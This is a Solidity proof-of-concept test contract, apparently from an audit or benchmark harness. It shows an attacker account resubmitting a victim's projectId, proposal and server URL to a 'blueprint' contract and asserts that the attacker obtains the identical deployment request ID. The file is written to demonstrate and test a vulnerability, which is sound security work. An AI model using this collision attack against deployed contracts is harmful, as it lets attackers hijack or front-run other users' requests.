// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9003_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server.example";

        vm.prank(victim);
        bytes32 victimReq = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, serverURL);
        assertEq(victimReq, blueprint.getLatestDeploymentRequestID(victim), "victim request mismatch");

        vm.prank(attacker);
        bool success;
        bytes32 attackerReq;
        try blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, serverURL) returns (bytes32 req) {
            success = true;
            attackerReq = req;
        } catch {
            success = false;
        }

        // Harmful outcome: attacker must be able to reproduce the victim requestID
        // from a different sender using the same projectId/proposal/serverURL.
        assertTrue(success, "attacker could not submit same projectId");
        assertEq(attackerReq, victimReq, "requestID not reproduced");
    }
}
